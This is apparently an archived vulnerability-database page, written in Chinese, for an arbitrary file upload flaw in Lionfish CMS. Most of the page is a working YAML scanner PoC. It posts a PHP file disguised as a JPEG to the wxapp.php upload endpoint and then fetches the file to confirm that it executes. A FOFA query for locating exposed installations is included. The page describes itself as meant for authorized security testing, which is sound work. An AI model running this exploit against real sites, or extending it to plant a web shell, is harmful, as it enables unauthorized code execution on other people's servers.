---
title: 'lionfish-cms-wxapp-php-upload: 狮子鱼 CMS 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: ''
product: lionfish cms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/lionfish-cms-wxapp-php-upload.yaml
biupoc_url: https://poc.biu.life/ti/mdjGUmYUk8_9O6nIqGehdxQ-4wgIMG07P1f2D3y4bbFj1p3UsBIpf-A6Mm1Q_lvVuFFIWzcOEukLHOcse5Xrz-sNPpDGM-M0i7K-I94Pt0QpfgUhy1tAKVZk
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS%20wxapp.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.modb.pro/db/75702
- https://github.com/tzwlhack/Vulnerability/blob/main/%E7%8B%AE%E5%AD%90%E9%B1%BC%E7%A4%BE%E5%8C%BA%E5%9B%A2%E8%B4%AD%E7%B3%BB%E7%BB%9F%20wxapp.php%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_35938621/article/details/123825394
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS-image_upload.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://github.com/wgpsec/peiqi-wiki/blob/master/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS/README.md
- https://github.com/myh0st/scripts/blob/main/lionfish-cms-wxapp-php-upload.py
---

# lionfish-cms-wxapp-php-upload: 狮子鱼 CMS 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mdjGUmYUk8_9O6nIqGehdxQ-4wgIMG07P1f2D3y4bbFj1p3UsBIpf-A6Mm1Q_lvVuFFIWzcOEukLHOcse5Xrz-sNPpDGM-M0i7K-I94Pt0QpfgUhy1tAKVZk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：lionfish cms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: body="/seller.php?s=/Public/login"

## PoC

```yaml
id: lionfish-cms-wxapp-php-upload

info:
  name: 狮子鱼 CMS 任意文件上传
  author: xpoc,sharecast
  severity: critical
  verified: true
  description: |-
    fofa: body="/seller.php?s=/Public/login"
  reference:
    - https://www.cnblogs.com/KHZ521/p/14782653.html

set:
  r1: randomInt(40000, 44800)
  rboundary: randomLowercase(8)
  randname: randomLowercase(6)
rules:
  r0:
    request:
      method: POST
      path: /wxapp.php?controller=Goods.doPageUpload
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "------WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"upfile\"; filename=\"{{randname}}.php\"\r\nContent-Type: image/jpeg\r\n\r\n<?php echo md5({{r1}});unlink(__FILE__);?>\r\n------WebKitFormBoundary{{rboundary}}--\r\n"
    expression: response.status == 200 && response.body.bcontains(bytes(".php"))
    output:
      search: '"image_o\":\"https?:\\\\/\\\\/.*?\\/(?P<path>.*?)\"".bsubmatch(response.body)'
      path: replaceAll(search["path"], "\\", "")
  r1:
    request:
      method: GET
      path: /{{path}}
    expression: response.status == 200 && response.body.bcontains(bytes(md5(string(r1))))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_lionfish-cms-wxapp-php-upload-狮子鱼-cms-任意文件上传.yaml`](../../pocs/2025/2025_lionfish-cms-wxapp-php-upload-狮子鱼-cms-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/lionfish-cms-wxapp-php-upload.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS%20wxapp.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.modb.pro/db/75702
- https://github.com/tzwlhack/Vulnerability/blob/main/%E7%8B%AE%E5%AD%90%E9%B1%BC%E7%A4%BE%E5%8C%BA%E5%9B%A2%E8%B4%AD%E7%B3%BB%E7%BB%9F%20wxapp.php%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_35938621/article/details/123825394
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS-image_upload.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://github.com/wgpsec/peiqi-wiki/blob/master/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS/README.md
- https://github.com/myh0st/scripts/blob/main/lionfish-cms-wxapp-php-upload.py
